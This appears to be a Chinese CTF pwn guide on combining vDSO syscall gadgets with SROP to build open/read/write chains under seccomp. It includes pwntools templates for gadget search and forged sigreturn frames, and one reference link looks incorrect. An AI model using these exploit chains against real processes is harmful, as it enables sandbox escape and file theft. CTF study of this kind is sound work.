---
title: "CTF Pwn - vDSO 与 SROP/ORW 组合利用"
categories: ["pwn"]
topics:
  - "vDSO 定位与 gadget 提取"
  - "SROP / rt_sigframe 伪造"
  - "sigreturn 的显式与隐式触发"
  - "ORW 链与 openat/sendfile 变体"
  - "seccomp 白名单下的替代 syscall"
signals:
  - "题目 binary 静态链接或极小，没有 libc 可用"
  - "程序内找不到 syscall; ret，或 syscall 指令被 seccomp 拦掉"
  - "存在 read 溢出但可控字节数很少（栈帧够大、可直接铺 frame）"
  - "栈上有 SIGRETURN 提示，或题目名带 srop/sigreturn"
  - "maps 里出现 [vdso]，且需要不依赖 libc 的 syscall 入口"
  - "seccomp 只放行 read/write/openat 等少数 syscall，execve 被禁"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - vDSO 与 SROP/ORW 组合利用

> **适用版本**：Linux x86_64（kernel 4.x–6.x 行为一致；`[vdso]` 布局与 `AT_SYSINFO_EHDR` 的具体偏移随内核与发行版变化，需实测）。pwntools 4.10+，seccomp-tools 1.6+。
> **最后更新**：2026-12-08
> **覆盖**：vDSO 定位与 gadget 提取、x86_64 `rt_sigframe` 布局与 SROP 伪造、sigreturn 的两种触发、SROP→ORW 三帧链、`openat`/`sendfile`/`execve` 被禁时的收尾、seccomp 交互与常见坑。
> **参考**：见文末「参考来源」，共 7 条。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

拿到 binary 先做四件事，顺序固定，避免过早陷入细节。

**1. 判定链接方式与 syscall 可用性**。`file ./chall` + `checksec --file=./chall`。`statically linked` 且体积 < 100KB，基本可以断定没有 libc 可泄漏、没有 `system`，路线只能是 syscall 系（SROP / ret2syscall / shellcode）。动态链接但只有一次极小溢出（如 `read(0, buf, 0x20)`，铺不下完整 ROP 链）时，SROP 是天然选择：一帧 0xF8 字节就能完成一次 syscall。

**2. 找 syscall 指令**。`ROPgadget --binary ./chall --only "syscall|pop|ret"`。三种结果：有 `syscall; ret` 就直接拼 ORW ROP，不必上 SROP；只有 `syscall; leave; ret` 这类带副作用的序列，`leave` 会毁栈，改用 SROP 更干净；完全没有则转向 vDSO 或 `int 0x80`，本文主线。

**3. 看 seccomp**。`seccomp-tools dump ./chall`，关注三件事：`open` 是否被禁（只能 `openat`）、`execve` 是否被禁（必须 ORW 收尾）、`read`/`write` 是否被限。若存在 arch 检查（`if (arch != ARCH_X86_64) kill`），`int 0x80` 走 32 位 ABI 会被杀，必须用 x86_64 的 `syscall`——**这条几乎决定 vDSO 是唯一出路**。

**4. 确认 vDSO 存在**。`cat /proc/self/maps` 看是否有 `[vdso]`。现代 Linux 默认开启，但精简 rootfs、`CONFIG_VDSO=n` 或 QEMU 用户态模拟环境中可能缺失，需实测；程序内可用 `getauxval(AT_SYSINFO_EHDR)` 自检。

Triage 结论写成一句话，例如「静态链接、无 syscall gadget、seccomp 禁 execve 与 open、有 vDSO」→ 路线锁定 `vDSO syscall + SROP + openat/read/write`。

## 核心知识点

### 1. vDSO 为什么有价值

vDSO 是内核映射到用户态的一小段 ELF 共享对象，把 `clock_gettime`、`gettimeofday`、`time`、`getcpu` 等"只读内核数据"的调用降级为用户态读内存。对 pwn 而言价值不在这些函数，而在它**必然包含 `syscall` 指令和 `__kernel_rt_sigreturn`**：`__vdso_clock_gettime` 的慢路径内部就是 `syscall`，信号返回的 trampoline 也在这里。

四类典型场景：**无 libc**（1KB–20KB 的 baby 题，没有 `syscall; ret` 可用）；**syscall 被过滤或位置尴尬**（binary 里唯一那处 `syscall` 位于会先执行破坏性指令的路径上，vDSO 的上下文干净）；**可写字节极少**（vDSO 固定页内偏移 + SROP 单帧，比长 ROP 链省字节）；**gadget 缺失**（没有 `pop rdi; ret` 时，SROP 把寄存器值直接写死在 frame 里，完全不需要 pop 序列）。

代价是 vDSO 地址每进程随机化（ASLR），必须先泄漏或在同一进程内读取。

### 2. 定位 vDSO

五条路径，按可靠性排序：

- **`/proc/<pid>/maps` 的 `[vdso]` 行**：形如 `7ffd3a2f0000-7ffd3a2f2000 r-xp 00000000 00:00 0 [vdso]`，起始地址即 vDSO base。pwntools 用 `p.libs()` 或 `p.maps()`，注意 `libs()` 的 key 常是 `linux-vdso.so.1` 而非 `[vdso]`，两个都要查。
- **`AT_SYSINFO_EHDR`（auxv 第 33 项）**：内核把 auxv 放在初始 `rsp` 之上的栈区，`AT_SYSINFO_EHDR = 33`，值即 base。若只泄漏了栈地址，沿栈按 16 字节对齐扫 `0x21` 后跟一个 `0x7f..` 指针即可定位；auxv 以 `a_type = AT_NULL (0)` 结尾。这是"只能泄漏栈、拿不到 maps"时的唯一解。
- **gdb 内 `info proc mappings`**：本地调试最直观，直接给出 `[vdso]` 区间，配合 `x/20i <base>+off` 反汇编。附加后地址与单独运行不同，但**页内偏移不变**。
- **`readelf -S /proc/<pid>/map_files/<start>-<end>`**：列出 vDSO 节表，确认 `.text`、`.rodata`、`.eh_frame` 的页内偏移。需同 uid 且 `ptrace_scope` 允许。
- **导出符号**：`readelf --dyn-syms` 看 `__vdso_clock_gettime`、`__vdso_gettimeofday`、`__vdso_time`、`__vdso_getcpu`。`__kernel_rt_sigreturn` 通常不在动态符号表里（`LOCAL` 或干脆无符号），只能在 `syscall` 指令附近反汇编找。

**关键认知**：vDSO base 每进程随机，但同一内核上**页内偏移固定**，本地测出的 offset 远端通常可用；跨发行版/内核版本会变，此时应现场泄漏 base 后在内存里搜 `0f 05 c3`，而不是硬编码。

### 3. vDSO 内可用 gadget

`.text` 里通常能找到三类：

- `syscall; ret`（字节 `0f 05 c3`）——`__vdso_clock_gettime` 等函数的公共尾部，最有用。
- `syscall` 后接 `cmp`/`jmp` 的序列——内核不支持 vDSO 快速路径时走的 fallback，可用但需处理后续指令。
- `__kernel_rt_sigreturn`——实现是 `mov eax, 15; syscall`（或等价序列），地址常在 `.text` 末尾附近。它是 SROP 的官方入口，但**手写 `syscall` 号 15 效果等价**。

pwntools 的 `ELF()` 读不了 vDSO：它需要真实磁盘路径，而 vDSO 没有。两种替代，先拿 base 再手动加偏移：

```python
base = [l.split('-')[0] for l in open('/proc/self/maps') if '[vdso]' in l][0]
base = int(base, 16)
syscall_ret = base + OFFSET      # OFFSET 由 readelf -S 或 gdb 反汇编实测，勿硬编码猜
# 版本不确定时改为在区间内按字节搜：idx = blob.find(b'\x0f\x05\xc3')
```

按字节搜索不依赖内核版本，是远端最稳的做法。

### 4. SROP 原理与 rt_sigframe 布局

信号处理路径：内核在用户栈上压一个 `rt_sigframe`（全部寄存器、信号掩码、`siginfo`），跳到用户 handler；handler 返回时执行 `rt_sigreturn`，内核从 frame 恢复寄存器与栈。**攻击点在于内核完全信任 frame 内容**——控制栈上 frame 就等于控制 `rt_sigreturn` 之后的所有寄存器，含 `rip`、`rsp`、`rax`。

x86_64 的 `struct rt_sigframe` 依次为：`struct ucontext uc`（内部 `uc_mcontext.gregs[23]`，`R8, R9, R10, R12, R13, R14, R15, RDI, RSI, RBP, RBX, RDX, RAX, RCX, RSP, RIP, EFL, CSGSFS, ERR, TRAPNO, OLDMASK, CR2`）；`struct siginfo`（128 字节）；`struct _fpstate`（512 字节 `fxsave` 格式）。

从 frame 起始（当前 `rsp` 指向处）到关键字段的常见偏移：`rdi` → `0x68`，`rsi` → `0x70`，`rbp` → `0x78`，`rbx` → `0x80`，`rdx` → `0x88`，`rax` → `0x90`，`rcx` → `0x98`，`rsp` → `0xA0`，`rip` → `0xA8`，`efl` → `0xB0`，`csgsfs` → `0xB8`。

**这组偏移必须实测核对**（`ucontext` 前缀字段在不同内核/头文件版本上可能有差异，尤其 `uc_stack`、`uc_sigmask` 的位置）。核对办法：最小 C 程序 `raise(SIGUSR1)`，在 handler 里打印 `&((ucontext_t*)0)->uc_mcontext.gregs[i]` 的偏移；或 gdb 里 `catch signal SIGSEGV` 观察内核压的 frame。pwntools 的 `SigreturnFrame()` 已按主流内核实现，可直接用。

**触发条件**：`rax = 15` 且执行 `syscall`（x86_64 的 `rt_sigreturn` 号是 15）。内核不做参数校验，直接从当前 `rsp` 读 frame——所以利用只需要两件事：`rax` 置 15、`rsp` 指向伪造 frame。

`SigreturnFrame` 唯一的坑：`rip` 与 `rsp` 必须都设，且 `frame.rax` 表示**恢复后**的 `rax`（下一次 syscall 的号），不是触发用的 15；触发用的 15 由 gadget 序列负责。

### 5. sigreturn 的两种触发

**显式触发**：`pop rax; ret` → `15`，再 ret 到 `syscall`（binary 或 vDSO 里的都行）。最可控，前提是有 `pop rax; ret`。

**隐式触发**：`syscall` 返回后 `rax` 恰好为 15（典型是 `read` 读入 15 字节，返回值即 15），随后代码路径再次执行 `syscall`，而此刻 `rsp` 已被溢出数据控制，内核遂把攻击者数据当 frame 解析。不需要 `pop rax`，但必须精确控制 `read` 返回长度——**payload 恰好 15 字节时 `read` 返回 15，下一次 `syscall` 即 sigreturn**，这是很多"读不满就失败"的题的实际解法。

变体：先 `read(0, buf, 15)` 让 `rax=15`，再 `ret` 到 `syscall`。本质同隐式触发，可控性更好。

**为什么重要**：显式触发依赖 `pop rax; ret`，极小 binary 里常不存在；而"读 15 字节"是任何有 `read` 的程序都具备的能力。看到 `read(0, buf, N)` 且 `N >= 15` 时优先考虑隐式路线。

### 6. SROP→ORW 三帧链

一帧一次 syscall。ORW 要三次：`open`/`openat`、`read`、`write`。每帧的 `rip` 指向 `syscall; ret`，`rsp` 指向下一帧起始，`rax` 是本次 syscall 号，`rdi/rsi/rdx` 是参数。

内存选址原则：frame 区放 bss 或已知栈地址（需泄漏或 non-PIE）；`"/flag\0"` 必须先落在已知可写地址，最省是塞进 frame 后面的 padding，更稳的是用一次 `read` 读进 bss 固定偏移；数据 buffer 用 bss 并与 `write` 复用同一地址。**PIE + 无泄漏时 `frame.rsp` 无法写绝对地址，这是三帧链的死穴**，解法是靠 `read` 把下一帧读到 bss（见 Step 5 的失败分支）。

布局示例（bss = `0x404000`，frame 步长 0x100，单帧 0xF8 字节）：

| 帧 | rax | rdi | rsi | rdx | rip | rsp |
| --- | --- | --- | --- | --- | --- | --- |
| frame0 @0x404000 | 2 (open) | 0x404400 | 0 | 0 | syscall_ret | 0x404100 |
| frame1 @0x404100 | 0 (read) | 3 | 0x404500 | 0x100 | syscall_ret | 0x404200 |
| frame2 @0x404200 | 1 (write) | 1 | 0x404500 | 0x100 | syscall_ret | 0x404400 |

字符串 `/flag\0` 放 `0x404400`，数据 buffer 放 `0x404500`；frame2 的 `rsp` 只需可写，不与 buffer 重叠。

**参数注意**：`open` 的 `rsi` 是 `O_RDONLY=0`；只放行 `openat` 时必须用 `openat(AT_FDCWD, path, 0)`，`rdi = -100` 要按 64 位补码写成 `0xffffffffffffff9c`。

### 7. 无 syscall gadget 时的三条替代

- **`int 0x80`**：32 位 ABI，`eax` 是号（`open=5`、`read=3`、`write=4`），参数在 `ebx/ecx/edx`。致命限制是所有指针必须 < 4GB，而 PIE 的 bss 在 `0x55..`、栈在 `0x7ff..`，均不可用；只有 non-PIE（bss 在 `0x0804..`）或能 `mmap(MAP_32BIT)` 时可行。seccomp 有 arch 检查时会被直接 kill。
- **vDSO 的 `syscall`**：见第 3 节，`int 0x80` 被禁时的主选。
- **libc 里的 `syscall` 片段**：动态链接题用 libc base + offset，offset 由 `ROPgadget --binary libc.so.6 --only "syscall|ret"` 实测。libc 版本必须与远端一致，否则 offset 全错。

优先级：有 `syscall; ret` → 直接 ROP；动态链接 → libc 里找；静态/极小 → vDSO；最后才是 `int 0x80`。

### 8. 与 seccomp 的交互

`seccomp-tools dump ./chall` 输出 BPF 伪代码，重点看 `A = sys_number` 之后的比较链：

- **只放行 `read/write/openat`**：SROP 链必须用 `openat`（号 257），`open`（号 2）会被 kill。
- **`execve` 被禁**：必须 ORW 到 stdout，不能起 shell。`write(1, ...)` 最简；若 `write` 也被限，用 `sendfile(1, fd, NULL, 0x100)`（号 40）——`rdi=out_fd, rsi=in_fd, rdx=NULL, r10=count`，**第 4 参数在 `r10` 而非 `rcx`**，`SigreturnFrame` 支持显式设 `r10`。
- **只留 `open`**：反向处理，`rax=2`，`rsi=0`。
- **参数级过滤**：少数题用 BPF `ld [x]` 读参数内存检查路径前缀，只能靠路径构造绕过（`//flag`、`/./flag`），或先 `chdir` 再 `open("flag")`。
- **arch 检查**：`int 0x80` 路线作废。

组合坑：**`rt_sigreturn` 自己也可能被过滤**。白名单里没有 15 时 SROP 直接不可用，必须先 dump 确认，不要假设 SROP 万能；也有题故意放行 15 但禁 32 位的 `sigreturn`（号 119），那是在等你用 SROP。

## 攻击链与解题流程

### Step 1：静态侦察与路线判定

**目的**：在写 exploit 前确定「有没有 syscall」「seccomp 放行什么」「vDSO 是否可用」，避免写完 ROP 才发现 `execve` 被禁。
**命令**：`file ./chall; checksec --file=./chall`，`ROPgadget --binary ./chall --only "syscall|pop|ret" | head -50`，`seccomp-tools dump ./chall`。
**失败分支**：`Static: true` 且 < 50KB → 走无 libc 路线；完全无 `syscall` → 记录"需 vDSO"；报 `Unable to dump seccomp` → 无 seccomp，直接 ret2syscall/execve，后续步骤不必走；报权限错误 → 用 `strace -f ./chall` 辅助，或直接读 `prctl` 调用点。

### Step 2：构造最小 SROP 验证原语

**目的**：先用一帧 `write(1, addr, len)` 验证「能控制 frame 且内核接受伪造的 sigreturn」，再谈 ORW。跳过这步，失败时无法区分是 frame 偏移错、gadget 错还是地址错。
**命令**：

```python
frame = SigreturnFrame()
frame.rax, frame.rdi, frame.rsi, frame.rdx = 1, 1, leak_addr, 0x100   # write
frame.rip, frame.rsp = syscall_ret, next_frame_addr
payload = flat({off: pop_rax_ret, off+8: 15, off+16: syscall_ret, off+24: bytes(frame)})
```

**失败分支**：进程直接 `SIGSEGV` 且 `dmesg` 无输出 → frame 偏移错，按第 4 节 gdb 方法重测；静默退出（`SIGSYS`）→ seccomp 拦了 15，回 Step 1 重看白名单；`write` 输出长度不对 → `rsi`/`rdx` 错，记住 `SigreturnFrame` 字段是恢复后的值。

### Step 3：泄漏 vDSO base 或 syscall 地址

**目的**：拿到 `syscall; ret` 的运行时地址；binary 里已有 `syscall` 时此步可跳过。
**命令**：

```python
p.recvuntil(b'> ')
p.sendline(b'%p')                                   # 若有格式化字符串/指针泄漏
vdso = [v for k, v in p.libs().items() if 'vdso' in k.lower()]
```

**失败分支**：无任何泄漏 → 走 Step 4 的"相对寻址"；泄漏到 `linux-vdso.so.1` 但地址为 0（QEMU 用户态）→ vDSO 不可用，回退 libc `syscall` 或 `int 0x80`；泄漏到的是 `[vdso]` 的 end 而非 start → 减去区间长度取 base。

### Step 4：布置字符串与 buffer

**目的**：把 `/flag\0` 和数据缓冲区放到已知可写地址，且地址能写进 frame 的 `rdi/rsi/rdx`。
**命令**：

```python
path = e.bss() + 0x400            # 方案 A：路径串直接由 read 读进来
f0 = SigreturnFrame(); f0.rax, f0.rdi, f0.rsi, f0.rdx = 0, 0, path, 0x10   # read(0, path, 0x10)
f0.rip, f0.rsp = syscall_ret, e.bss() + 0x100
```

**失败分支**：bss 不可写 → 改用栈；PIE 且无泄漏 → 用 `read` 把 frame 整段读到 bss，再 `ret` 到 `syscall`（需 `pop rsp; ret` 或 `leave; ret` 把 `rsp` 指到 bss 起点）；连 bss 地址都未知 → 见下一条。

### Step 5：PIE + 无泄漏下的相对 frame 链

**目的**：拿不到绝对地址时，仍让三帧首尾相接。
**命令**：

```python
# 思路：不预设 frame 地址，用一次 read(0, rsp, N) 把整条链读到溢出点之后
# 前提：有 pop rsp 可把 rsp 指到栈上溢出区，或 read 的目标本身就是已知相对位置
payload = flat({off: pop_rsp_ret, off+8: frame_base}, bytes(frame0))
```

**失败分支**：既无 bss 泄漏也无 `pop rsp` → 三帧链不可行，改单帧 ret2syscall（需 `pop rdi/rsi/rdx` 三件套），或 `execve("/bin/sh")`（若未禁）。此分支应重新评估题目是否本就期望"单次 syscall"而非完整 ORW。

### Step 6：拼三帧、打远端并做稳定性验证

**目的**：把验证过的单帧扩展为 `openat → read → write`，并确认 20 次运行都稳定。
**命令**：

```python
chain = bytes(frame_open) + bytes(frame_read) + bytes(frame_write)
p.send(flat({off: pop_rax_ret, off+8: 15, off+16: syscall_ret}, chain))
# 稳定性：for i in $(seq 1 20); do python3 exp.py REMOTE | grep -q 'flag{' && echo OK; done
```

**失败分支**：只输出第一段或乱码 → `frame.rsp` 链断裂（后一帧起点算错 0x100）；`open` 返回 -1 → 路径被 buffer 覆盖或 seccomp 只认 `openat`；`write` 无输出 → fd 不是 3，先 `write(1, &rax, 8)` 打印 `open` 返回值；间歇失败 → `recvuntil` 匹配过松读到残留，或远端内核 frame 偏移不同（对齐 `uname -r` 与 libc 版本）。

## 常见变体与绕过

| 变体 | 触发条件 | 关键差异 | 绕过要点 |
| --- | --- | --- | --- |
| 显式 SROP | 有 `pop rax; ret` + 任意 `syscall` | 最标准，`rax=15` 硬编码 | `pop rax` 后要 ret 到 `syscall`，不是 frame |
| 隐式 SROP（读 15 字节） | `read` 返回值进 `rax` 且后续有 `syscall` | 不需 `pop rax`，payload 恰好 15 字节 | 精确控制 `read` 长度，多一字节就偏 |
| vDSO syscall | binary 无 `syscall`、静态链接 | 需先泄漏 vDSO base | base 每进程随机，页内 offset 固定；跨内核用字节搜 |
| `int 0x80` | x86_64 但只放行 32 位 ABI | 指针必须 < 4GB | non-PIE 或 `mmap(MAP_32BIT)`；arch 检查时不可用 |
| `openat` 替代 `open` | seccomp 只放行 `openat` | 号 257，`rdi = -100` | `-100` 要写成 `0xffffffffffffff9c` |
| `sendfile` 替代 read+write | `write` 被限 | 号 40，第 4 参数在 `r10` | frame 里显式设 `r10`，`rdx = NULL` |
| `execve` 被禁 | 白名单无 59 | 无法起 shell | 必须 ORW 到 stdout；`execveat`（322）若放行可试 |
| frame 落在栈上（PIE 无泄漏） | 无 bss 泄漏、无 `pop rsp` | 绝对地址未知，`frame.rsp` 无法串链 | 单帧 + `read` 到 bss，或 `leave; ret` 相对定位 |
| seccomp 过滤 15 | 白名单无 `rt_sigreturn` | SROP 完全不可用 | 回退 ROP；或找 32 位 `sigreturn`（119）路径 |
| 无 `[vdso]`（`CONFIG_VDSO=n`/qemu-user） | 精简镜像或模拟环境 | 没有 vDSO 可用 | 改用 libc `syscall` 片段或 `int 0x80` |
| frame 带 `fpstate` 校验 | 部分内核要求 `fpstate` 可写 | 指针为 0 时 `SIGSEGV` | 尾部填零或指向可写区，需实测 |

## 工具与脚本模板

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| pwntools | 4.10+ | `SigreturnFrame`、`flat`、`p.libs()` |
| ROPgadget | 7.4+ | 找 `syscall; ret`、`pop rax` |
| seccomp-tools | 1.6+ | `dump` 解析 BPF 白名单 |
| gdb + pwndbg | 2023+ | `info proc mappings`、`catch signal`、偏移核对 |
| readelf / nm | binutils 2.38+ | 读 vDSO 节表与动态符号 |
| one_gadget | 1.9+ | 辅助确认 libc 中的 `syscall` 片段 |

### 模板 1：vDSO 定位与 syscall gadget 搜索

```python
from pwn import *

def find_vdso_syscall(p):
    """从 maps 取 [vdso] base，再在 2 页内存里搜 syscall;ret（0f 05 c3）"""
    base = None
    for line in open(f'/proc/{p.pid}/maps'):
        if '[vdso]' in line:
            base = int(line.split('-')[0], 16)
            break
    if base is None:
        log.failure('no vdso in maps'); return None, None
    with open(f'/proc/{p.pid}/mem', 'rb') as m:      # 需 ptrace 权限，否则用 gdb 反汇编
        m.seek(base); blob = m.read(0x2000)
    idx = blob.find(b'\x0f\x05\xc3')
    if idx < 0:
        log.failure('syscall;ret not found, use gdb disas'); return base, None
    log.success(f'base={hex(base)} syscall_ret={hex(base + idx)}')
    return base, base + idx
```

### 模板 2：三帧 ORW 构造

```python
from pwn import *

def build_orw_chain(syscall_ret, bss, path_addr, use_openat=False):
    """open/openat(path) -> read(3, buf, 0x100) -> write(1, buf, 0x100)
       布局：f0@bss+0x000，f1@bss+0x100，f2@bss+0x200，串@+0x400，buf@+0x500"""
    buf, nr = bss + 0x500, 257 if use_openat else 2
    f0, f1, f2 = SigreturnFrame(), SigreturnFrame(), SigreturnFrame()

    f0.rax, f0.rsi, f0.rdx = nr, 0, 0
    f0.rdi = -100 if use_openat else path_addr          # AT_FDCWD = -100，按补码写
    f0.rip, f0.rsp = syscall_ret, bss + 0x100

    f1.rax, f1.rdi, f1.rsi, f1.rdx = 0, 3, buf, 0x100
    f1.rip, f1.rsp = syscall_ret, bss + 0x200

    f2.rax, f2.rdi, f2.rsi, f2.rdx = 1, 1, buf, 0x100
    f2.rip, f2.rsp = syscall_ret, bss + 0x400

    return bytes(f0) + bytes(f1) + bytes(f2)
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 | 修正 |
| --- | --- | --- | --- |
| `frame.rax` 写成 15 | 恢复后又执行 `rt_sigreturn` 而非目标 syscall | gdb `catch syscall` 看下一条 | `frame.rax` 是恢复后的值，15 只用于触发 |
| `frame.rsp` 指向自身或帧内部 | 无限循环、`SIGSEGV` | `p.maps()` 打印地址，手算下一帧起点 | 步长至少 0xF8，按 0x100 对齐规划 |
| 偏移 `0x68/0x70/...` 套错内核 | 寄存器值全错，`rdi` 变成垃圾 | 第 4 节的 gdb 偏移核对 | 按实测重填，或直接用 `SigreturnFrame()` |
| `openat` 的 `rdi` 写成 100 | `openat` 返回 -1 | 先 `write(1, &rax, 8)` 打印返回值 | `-100` → `0xffffffffffffff9c` |
| bss 地址落在只读段 | `read` 返回 -1 或 `SIGSEGV` | `readelf -S` 看段权限 | 用 `e.bss()` 而非手写，或改栈 |
| 字符串与 buffer 重叠 | 路径被读进来的数据覆盖成垃圾 | gdb 在 `open` 前 `x/s` 路径 | 两者间隔 ≥0x100，布局先算好 |
| seccomp 拦 15 | 静默退出（`SIGSYS`） | `seccomp-tools dump` 查 15 | 回退 ROP 或换触发方式 |
| vDSO offset 硬编码 | 本地成功、远端 `SIGSEGV` | 远端 `uname -r` 对比 | 改为内存字节搜 `0f 05 c3` |
| `int 0x80` 指针越界 | syscall 返回 -14（`EFAULT`） | 看 `rax` 是否为 -14 | 换 vDSO `syscall` 或 `mmap` 低地址 |
| `sendfile` 用 `rcx` 传 count | 写出 0 字节 | `strace` 看参数 | 第 4 参数在 `r10` |
| payload 长度不是 15 | 隐式触发不成立，流程走偏 | 在 `read` 返回处下断点看 `rax` | 补/截到 15 字节，或改走显式触发 |
| `SigreturnFrame` 未设 `rip` | 跳到 0 地址 | 打印 `frame.rip` | `rip` 与 `rsp` 必须都设 |

## 进阶方向

- **32 位 `sigreturn` 与 `rt_sigreturn` 的 ABI 差异**：前者（号 119）用 `sigcontext` 布局，与 64 位 `rt_sigframe` 完全不同；在 x86_64 上经 `int 0x80` 触发 32 位 `sigreturn`，可用于只放行 32 位 ABI 的白名单，但指针仍受 4GB 限制，需实测 compat 路径是否额外校验。
- **`fpstate` 校验绕过**：部分内核在 `rt_sigreturn` 时检查 `fpstate` 指针可写，为 0 直接 `SIGSEGV`；方向是按 `fxsave` 格式填充 frame 尾部，或找不做校验的版本。
- **vDSO 版本指纹**：不同内核的 vDSO 页内布局不同，可用 `.note.gnu.build-id` 反推内核版本，从而在无泄漏场景选对 offset——对"远端内核未知"的题很实用。
- **seccomp 的 TOCTOU**：BPF 只检查第一次 syscall 参数时，可用 `userfaultfd`/`FUSE` 在 `openat` 读路径期间篡改内容；进阶题偶见，需核对内核是否已修复该竞态。
- **aarch64 的对应物**：没有 `int 0x80`，vDSO 里是 `svc #0`；SROP 的 `rt_sigframe` 含 `fault_address`、`regs[31]`、`sp`、`pc`、`pstate`，偏移完全不同，必须按架构重测。

## 参考来源

### 1. Linux 内核 `arch/x86/entry/vdso/` 源码
https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/tree/arch/x86/entry/vdso
vDSO 的构建脚本与 `vdso.lds.S`，确认导出符号与 `.text` 布局。访问于 2026-12-08

### 2. Linux 内核 `arch/x86/kernel/signal.c`
https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/tree/arch/x86/kernel/signal.c
`setup_rt_frame` 中 frame 的压栈顺序，是偏移计算的权威来源。访问于 2026-12-08

### 3. pwntools 文档 `pwnlib.rop.srop`
https://docs.pwntools.com/en/stable/rop/srop.html
`SigreturnFrame` 的字段语义与寄存器映射，明确 `frame.rax` 是恢复后的值。访问于 2026-12-08

### 4. pwntools 文档 `pwnlib.tubes.process`
https://docs.pwntools.com/en/stable/tubes/processes.html
`Process.libs()` / `Process.maps()` 的返回格式，用于取 `[vdso]` 基址。访问于 2026-12-08

### 5. man-pages `vdso(7)`
https://man7.org/linux/man-pages/man7/vdso.7.html
vDSO 的定位方式、导出函数与 `AT_SYSINFO_EHDR` 的说明。访问于 2026-12-08

### 6. man-pages `sigreturn(2)`
https://man7.org/linux/man-pages/man2/sigreturn.2.html
`rt_sigreturn` 的语义、`rax=15` 约定与"内核不做参数校验"的行为边界。访问于 2026-12-08

### 7. seccomp-tools 项目主页
https://github.com/amiradata/seccomp-tools
`dump` 子命令的 BPF 伪代码输出格式与白名单判读方法。访问于 2026-12-08
